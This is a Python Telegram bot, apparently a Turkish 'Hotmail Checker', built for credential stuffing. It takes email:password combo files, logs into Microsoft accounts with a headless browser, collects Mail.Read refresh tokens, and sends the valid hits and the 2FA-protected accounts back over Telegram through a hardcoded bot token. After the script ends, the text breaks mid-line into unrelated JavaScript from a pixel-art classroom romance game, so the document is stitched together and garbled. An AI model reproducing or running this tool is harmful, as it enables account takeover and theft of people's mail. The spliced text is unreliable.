import os
import sys
import json
import time
import threading
import requests
from concurrent.futures import ThreadPoolExecutor, as_completed
from playwright.sync_api import sync_playwright, TimeoutError as PWTimeout

BOT_TOKEN = os.environ.get("BOT_TOKEN", "8802539702:AAEZuTohart9RA5j_laukV6iCd3F8db35oc")
ADMIN_ID = int(os.environ.get("ADMIN_ID", "7969180514"))

CLIENT_ID = "9e5f94bc-e8a4-4e73-b8be-63364c29d753"
AUTHORITY = "https://login.microsoftonline.com/consumers"
SCOPE = "https://graph.microsoft.com/Mail.Read offline_access"
REDIRECT = "https://login.microsoftonline.com/common/oauth2/nativeclient"
GRAPH_ME = "https://graph.microsoft.com/v1.0/me"
TOKEN_URL = f"{AUTHORITY}/oauth2/v2.0/token"

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
      "AppleWebKit/537.36 (KHTML, like Gecko) "
      "Chrome/120.0.0.0 Safari/537.36")

state = {
    "running": False, "stop": False, "threads": 2,
    "checked": 0, "total": 0, "valid": 0, "bad": 0,
    "twofa": 0, "errors": 0, "hits": [], "twofa_list": [],
    "msg_id": None, "chat_id": None,
}
lock = threading.Lock()

def tg(method, **params):
    try:
        r = requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/{method}",
                          data=params, timeout=20)
        return r.json()
    except Exception:
        return {"ok": False}

def send(chat_id, text, kb=None):
    p = {"chat_id": chat_id, "text": text}
    if kb:
        p["reply_markup"] = json.dumps(kb)
    return tg("sendMessage", **p)

def edit(chat_id, msg_id, text):
    tg("editMessageText", chat_id=chat_id, message_id=msg_id, text=text)

def get_file(file_id):
    r = tg("getFile", file_id=file_id)
    if not r.get("ok"):
        return None
    path = r["result"]["file_path"]
    url = f"https://api.telegram.org/file/bot{BOT_TOKEN}/{path}"
    try:
        return requests.get(url, timeout=60).text
    except Exception:
        return None

def send_doc(chat_id, filename, content):
    files = {"document": (filename, content.encode())}
    requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument",
                  data={"chat_id": chat_id}, files=files, timeout=60)

def browser_login(email, password, timeout=45000):
    with sync_playwright() as p:
        browser = p.chromium.launch(headless=True,
                                    args=["--no-sandbox", "--disable-dev-shm-usage"])
        ctx = browser.new_context(user_agent=UA, locale="en-US",
                                  viewport={"width": 1280, "height": 800})
        page = ctx.new_page()
        auth_url = (f"{AUTHORITY}/oauth2/v2.0/authorize"
                    f"?client_id={CLIENT_ID}&response_type=code"
                    f"&redirect_uri={REDIRECT}"
                    f"&scope={SCOPE.replace(' ', '%20')}&prompt=login")
        try:
            page.goto(auth_url, timeout=timeout, wait_until="domcontentloaded")
            page.wait_for_selector('input[type="email"], input[name="loginfmt"]',
                                   timeout=timeout)
            page.fill('input[type="email"], input[name="loginfmt"]', email)
            page.click('input[type="submit"], button[type="submit"]')
            page.wait_for_timeout(1500)
            try:
                page.wait_for_selector('input[type="password"], input[name="passwd"]',
                                       timeout=timeout)
            except PWTimeout:
                body = page.content().lower()
                if "doesn't exist" in body or "couldn't find" in body:
                    return "bad", None
                return "error:no_pass", None
            page.fill('input[type="password"], input[name="passwd"]', password)
            page.click('input[type="submit"], button[type="submit"]')
            page.wait_for_timeout(3000)
            url = page.url
            body = page.content().lower()
            if "nativeclient" in url and "code=" in url:
                from urllib.parse import urlparse, parse_qs
                code = parse_qs(urlparse(url).query).get("code", [None])[0]
                if code:
                    rt = exchange_code(code)
                    return ("valid", rt) if rt else ("error:token", None)
                return "error:no_code", None
            twofa = ["verify your identity", "approve sign in", "enter code",
                     "help us protect", "identity/confirm", "recover?mkt",
                     "email/confirm", "proofup", "kmsi"]
            if any(m in body for m in twofa) or "identity/confirm" in url:
                return "2fa", None
            bad = ["password is incorrect", "account doesn't exist",
                   "couldn't find", "wrong password",
                   "your account or password is incorrect"]
            if any(m in body for m in bad):
                return "bad", None
            return "bad", None
        except PWTimeout:
            return "error:timeout", None
        except Exception as e:
            return f"error:{type(e).__name__}", None
        finally:
            ctx.close()
            browser.close()

def exchange_code(code):
    try:
        r = requests.post(TOKEN_URL, data={
            "client_id": CLIENT_ID,
            "grant_type": "authorization_code",
            "code": code,
            "redirect_uri": REDIRECT,
            "scope": SCOPE,
        }, timeout=20)
        if r.status_code == 200:
            return r.json().get("refresh_token")
    except Exception:
        pass
    return None

def check_refresh(rt):
    try:
        r = requests.post(TOKEN_URL, data={
            "client_id": CLIENT_ID,
            "grant_type": "refresh_token",
            "refresh_token": rt,
            "scope": SCOPE,
        }, timeout=20)
        if r.status_code != 200:
            return "bad", ""
        access = r.json().get("access_token")
        me = requests.get(GRAPH_ME, headers={"Authorization": f"Bearer {access}"},
                          timeout=20)
        if me.status_code == 200:
            return "valid", me.json().get("userPrincipalName", "")
        return "bad", ""
    except Exception:
        return "error:net", ""

def run_scan(chat_id, accounts):
    with lock:
        state.update({
            "running": True, "stop": False, "checked": 0,
            "total": len(accounts), "valid": 0, "bad": 0,
            "twofa": 0, "errors": 0, "hits": [], "twofa_list": [],
            "chat_id": chat_id,
        })
        threads = state["threads"]
    msg = send(chat_id, f"⚡ Tarama başladı\nToplam: {len(accounts)}\nThread: {threads}")
    with lock:
        state["msg_id"] = msg.get("result", {}).get("message_id")

    def worker(acc):
        if state["stop"]:
            return
        email, pw = acc
        status, rt = browser_login(email, pw)
        with lock:
            if status == "valid":
                state["valid"] += 1
                state["hits"].append(f"{email}:{pw}:{rt}")
            elif status == "2fa":
                state["twofa"] += 1
                state["twofa_list"].append(f"{email}:{pw}")
            elif status.startswith("error"):
                state["errors"] += 1
            else:
                state["bad"] += 1
            state["checked"] += 1

    def progress():
        while True:
            time.sleep(5)
            with lock:
                if not state["running"]:
                    break
                c = state["checked"]; t = state["total"]
                v = state["valid"]; b = state["bad"]
                f = state["twofa"]; e = state["errors"]
                mid = state["msg_id"]; cid = state["chat_id"]
            pct = int(c / t * 100) if t else 0
            edit(cid, mid,
                 f"⚡ Tarama\n\n📊 {c}/{t} (%{pct})\n"
                 f"✔️ Valid: {v}\n🔒 2FA: {f}\n"
                 f"❌ Bad: {b}\n‼️ Hata: {e}\n\n/stop ile durdur")

    pt = threading.Thread(target=progress, daemon=True)
    pt.start()
    with ThreadPoolExecutor(max_workers=threads) as ex:
        futs = [ex.submit(worker, a) for a in accounts]
        for _ in as_completed(futs):
            pass
    with lock:
        state["running"] = False
        hits = list(state["hits"]); twofa = list(state["twofa_list"])
        v = state["valid"]; b = state["bad"]; f = state["twofa"]; e = state["errors"]
    if hits:
        send_doc(chat_id, "hits.txt", "\n".join(hits))
    if twofa:
        send_doc(chat_id, "2fa.txt", "\n".join(twofa))
    send(chat_id, f"✅ Bitti\n\nValid: {v}\n2FA: {f}\nBad: {b}\nHata: {e}")

def parse_combos(text):
    out, seen = [], set()
    for line in text.splitlines():
        line = line.strip()
        if not line or line.startswith("#") or ":" not in line:
            continue
        email, pw = line.split(":", 1)
        email = email.strip(); pw = pw.strip()
        if "@" not in email or not pw:
            continue
        if email.lower() in seen:
            continue
        seen.add(email.lower())
        out.append((email, pw))
    return out

def main_menu(chat_id):
    with lock:
        th = state["threads"]
    kb = {"inline_keyboard": [
        [{"text": f"⚙️ Thread: {th}", "callback_data": "thread"}],
    ]}
    send(chat_id, f"🔍 Hotmail Checker\n\nThread: {th}\n\nCombo dosyası gönder.", kb)

def thread_menu(chat_id):
    kb = {"inline_keyboard": [
        [{"text": "1", "callback_data": "th_1"},
         {"text": "2", "callback_data": "th_2"},
         {"text": "3", "callback_data": "th_3"}],
        [{"text": "4", "callback_data": "th_4"},
         {"text": "5", "callback_data": "th_5"},
         {"text": "8", "callback_data": "th_8"}],
        [{"text": "🔙 Geri", "callback_data": "menu"}],
    ]}
    send(chat_id, "⚙️ Thread seç:", kb)

def main():
    if not BOT_TOKEN or BOT_TOKEN == "BURAYA_TOKEN":
        print("BOT_TOKEN yok"); sys.exit(1)
    offset = 0
    print("Bot başladı")
    while True:
        try:
            r = requests.get(f"https://api.telegram.org/bot{BOT_TOKEN}/getUpdates",
                             params={"offset": offset, "timeout": 30}, timeout=35)
            data = r.json()
            if not data.get("ok"):
                time.sleep(3); continue
            for upd in data["result"]:
                offset = upd["update_id"] + 1
                if "callback_query" in upd:
                    cb = upd["callback_query"]
                    cid = cb["message"]["chat"]["id"]
                    d = cb["data"]
                    if d == "menu":
                        main_menu(cid)
                    elif d == "thread":
                        thread_menu(cid)
                    elif d.startswith("th_"):
                        with lock:
                            state["threads"] = int(d.split("_")[1])
                        send(cid, f"✅ Thread = {state['threads']}")
                        main_menu(cid)
                    continue
                if "message" not in upd:
                    continue
                msg = upd["message"]
                cid = msg["chat"]["id"]
                text = msg.get("text", "")
                if text == "/start":
                    main_menu(cid)
                elif text == "/stop":
                    with lock:
                        state["stop"] = True
                    send(cid, "⏹ Durduruluyor...")
                elif text == "/thread":
                    thread_menu(cid)
                elif "document" in msg:
                    if state["running"]:
                        send(cid, "⚠️ Zaten tarama var, /stop ile durdur.")
                        continue
                    content = get_file(msg["document"]["file_id"])
                    if not content:
                        send(cid, "❌ Dosya indirilemedi.")
                        continue
                    accounts = parse_combos(content)
                    if not accounts:
                        send(cid, "❌ Geçerli hesap yok.")
                        continue
                    send(cid, f"📂 {len(accounts)} hesap bulundu. Başlıyor...")
                    threading.Thread(target=run_scan, args=(cid, accounts),
                                     daemon=True).start()
        except Exception as e:
            print(f"[LOOP] {e}")
            time.sleep(5)

if __name__ == "__main__":
    main() 2, y - 18 - breathe, 26, 16, "#8b0000");
        drawPixelRect(x - 2, y - 10 - breathe, 8, 24, "#a52a2a");
        drawPixelRect(x + 24, y - 10 - breathe, 8, 24, "#a52a2a");
        drawPixelRect(x + 6, y - 8 - breathe, 18, 14, "#ffdbac");
        drawPixelRect(x + 4, y + 6 - breathe, 22, 16, "#1a1a1a");
        drawPixelRect(x - 2, y + 10 - breathe, 5, 14, "#ffdbac");
        drawPixelRect(x + 23, y + 10 - breathe, 5, 14, "#ffdbac");
        drawPixelRect(x + 5, y + 22 - breathe, 20, 30, "#222222");
        drawPixelRect(x + 4, y + 52 - breathe, 9, 6, "#ffffff");
        drawPixelRect(x + 15, y + 52 - breathe, 9, 6, "#ffffff");
    }

    function drawHumaWalking(x, y) {
        let walk = (animFrame % 2 === 0) ? 3 : 0;
        drawPixelRect(x + 2, y - 18, 26, 16, "#8b0000");
        drawPixelRect(x - 2, y - 10, 8, 24, "#a52a2a");
        drawPixelRect(x + 24, y - 10, 8, 24, "#a52a2a");
        drawPixelRect(x + 6, y - 8, 18, 14, "#ffdbac");
        drawPixelRect(x + 4, y + 6, 22, 16, "#1a1a1a");
        drawPixelRect(x - 2, y + 10, 5, 12, "#ffdbac");
        drawPixelRect(x + 23, y + 10, 5, 12, "#ffdbac");
        drawPixelRect(x + 5, y + 22, 20, 30, "#222222");
        drawPixelRect(x + 4 + walk, y + 52, 9, 6, "#ffffff");
        drawPixelRect(x + 15 - walk, y + 52, 9, 6, "#ffffff");
    }

    function drawEmir(x, y) {
        let walk = (animFrame % 2 === 0) ? 2 : 0;
        drawPixelRect(x + 6, y - 10, 14, 12, "#222");
        drawPixelRect(x + 4, y + 2, 20, 26, "#e74c3c");
        drawPixelRect(x + 6, y + 28, 16, 20, "#444");
        drawPixelRect(x + 4 + walk, y + 48, 7, 6, "#111");
        drawPixelRect(x + 13 - walk, y + 48, 7, 6, "#111");
    }

    function drawYusuf(x, y) {
        let walk = (animFrame % 2 === 0) ? 2 : 0;
        drawPixelRect(x + 6, y - 10, 14, 12, "#311");
        drawPixelRect(x + 4, y + 2, 20, 26, "#3498db");
        drawPixelRect(x + 6, y + 28, 16, 20, "#444");
        drawPixelRect(x + 4 + walk, y + 48, 7, 6, "#111");
        drawPixelRect(x + 13 - walk, y + 48, 7, 6, "#111");
    }

    // Ortada oturan rastgele diğer karakterler (kalabalık görünüm için)
    function drawExtraPerson(x, y, shirtColor) {
        drawPixelRect(x + 4, y - 12, 18, 8, "#111");
        drawPixelRect(x + 5, y - 4, 16, 10, "#d2b48c");
        drawPixelRect(x + 3, y + 6, 20, 16, shirtColor);
    }

    function draw() {
        updateButtonPositions();

        if (gameOverBad) {
            btnAsk.style.display = "none";
            btnNotAsk.style.display = "none";
            
            drawPixelRect(0, 0, canvas.width, canvas.height, "#1a0000");
            ctx.fillStyle = "#e74c3c";
            ctx.font = "bold 22px 'Courier New'";
            ctx.textAlign = "center";
            ctx.fillText("KÖTÜ SON", canvas.width / 2, canvas.height / 2 - 30);
            ctx.fillStyle = "#ffffff";
            ctx.font = "16px 'Courier New'";
            ctx.fillText("Büyük aşk başlamadan bitti...", canvas.width / 2, canvas.height / 2 + 10);
            ctx.font = "12px 'Courier New'";
            ctx.fillStyle = "#aaaaaa";
            ctx.fillText("[ Yeniden Başlamak İçin Dokun ]", canvas.width / 2, canvas.height / 2 + 60);
            ctx.textAlign = "left";
            return;
        }

        const current = script[currentStep];

        if (current.state === "fade_out") {
            btnAsk.style.display = "none";
            btnNotAsk.style.display = "none";
            
            drawPixelRect(0, 0, canvas.width, canvas.height, "#000000");
            ctx.fillStyle = "#ffb6c1";
            ctx.font = "bold 22px 'Courier New'";
            ctx.textAlign = "center";
            ctx.fillText("VE EKRAN KARARIR, BİTTİ <3", canvas.width / 2, canvas.height / 2 - 20);
            ctx.fillStyle = "#f1c40f";
            ctx.font = "bold 18px 'Courier New'";
            ctx.fillText("Büyük Aşkın Başlangıcı", canvas.width / 2, canvas.height / 2 + 25);
            ctx.textAlign = "left";
            return;
        }

        drawClassroomBackground();

        // Sınıftaki ortak masalar (Ortada ve yanlarda kalabalık hissi için)
        drawPixelRect(310, 290, 240, 55, "#a06536");
        drawPixelRect(325, 345, 22, 75, "#6b4216");
        drawPixelRect(515, 345, 22, 75, "#6b4216");
        drawPixelRect(405, 300, 45, 30, "#ffffff");

        // Sol ve sağ taraflardaki ekstra kalabalık öğrenciler
        drawExtraPerson(120, 280, "#8e44ad");
        drawExtraPerson(180, 290, "#16a085");
        drawExtraPerson(630, 285, "#d35400");
        drawExtraPerson(690, 275, "#7f8c8d");

        if (current.state === "friends_leaving") {
            drawEnsarSitting(390, 275);
            // Emir ve Yusuf kapıya doğru yürür, son durdukları yerde sabit kalırlar (tekrar etmez)
            let moveDist = Math.min(exitAnimProgress * 9, 340);
            drawEmir(330 + moveDist, 270);
            drawYusuf(370 + moveDist, 265);
        }
        else if (current.state === "drawing_alone") {
            drawEnsarSitting(390, 275);
            let penShake = (animFrame % 2) * 2;
            drawPixelRect(425 + penShake, 308, 4, 12, "#222");
        }
        else if (current.state === "huma_walking_over") {
            drawEnsarSitting(390, 275);
            // Hüma kalabalığın arasından (sağ taraftan) yürüyerek Ensar'ın yanına gelir ve durur
            let humaX = Math.max(470, 750 - (humaWalkProgress * 9.3));
            if (humaWalkProgress < 30) {
                drawHumaWalking(humaX, 235);
            } else {
                drawHumaStanding(470, 235);
            }
        }
        else if (current.state === "huma_standing") {
            drawEnsarSitting(390, 275);
            drawHumaStanding(470, 235);
            let penShake = (animFrame % 2) * 3;
            drawPixelRect(440 + penShake, 305, 4, 20, "#e74c3c");
        } 
        else if (current.state === "bell" || current.state === "lesson") {
            drawEnsarSitting(340, 280);
            drawHumaStanding(510, 235);
        }
        else if (current.state === "after_school") {
            drawEnsarSitting(390, 275);
            drawHumaStanding(470, 235);
        }
        else if (current.state === "choice") {
            drawEnsarSitting(390, 275);
            drawHumaStanding(470, 235);
        }

        // Diyalog veya Seçim Kutusu
        drawPixelRect(50, 360, 750, 100, "#000000");
        drawPixelRect(55, 365, 740, 90, "#151522");
        
        ctx.strokeStyle = "#427a90";
        ctx.lineWidth = 3;
        ctx.strokeRect(55, 365, 740, 90);

        if (current.state === "choice") {
            ctx.fillStyle = "#f1c40f";
            ctx.font = "bold 15px 'Courier New'";
            ctx.fillText("▶ Hüma:", 75, 390);
        } else {
            let displaySpeaker = current.speaker;
            if (displaySpeaker === "Ensar") {
                displaySpeaker = current.realEnsar;
            }

            ctx.fillStyle = "#f1c40f";
            ctx.font = "bold 16px 'Courier New'";
            ctx.fillText("▶ " + displaySpeaker, 75, 393);

            ctx.fillStyle = "#ffffff";
            ctx.font = "14px 'Courier New'";
            
            let text = current.text;
            if(text.length > 55) {
                let part1 = text.substring(0, 55);
                let part2 = text.substring(55);
                ctx.fillText(part1, 75, 420);
                ctx.fillText(part2, 75, 440);
            } else {
                ctx.fillText(text, 75, 425);
            }

            ctx.fillStyle = "#427a90";
            ctx.font = "11px 'Courier New'";
            ctx.fillText("[ Dokun ]", 705, 445);
        }
    }

    draw();
</script>

</body>
</html>
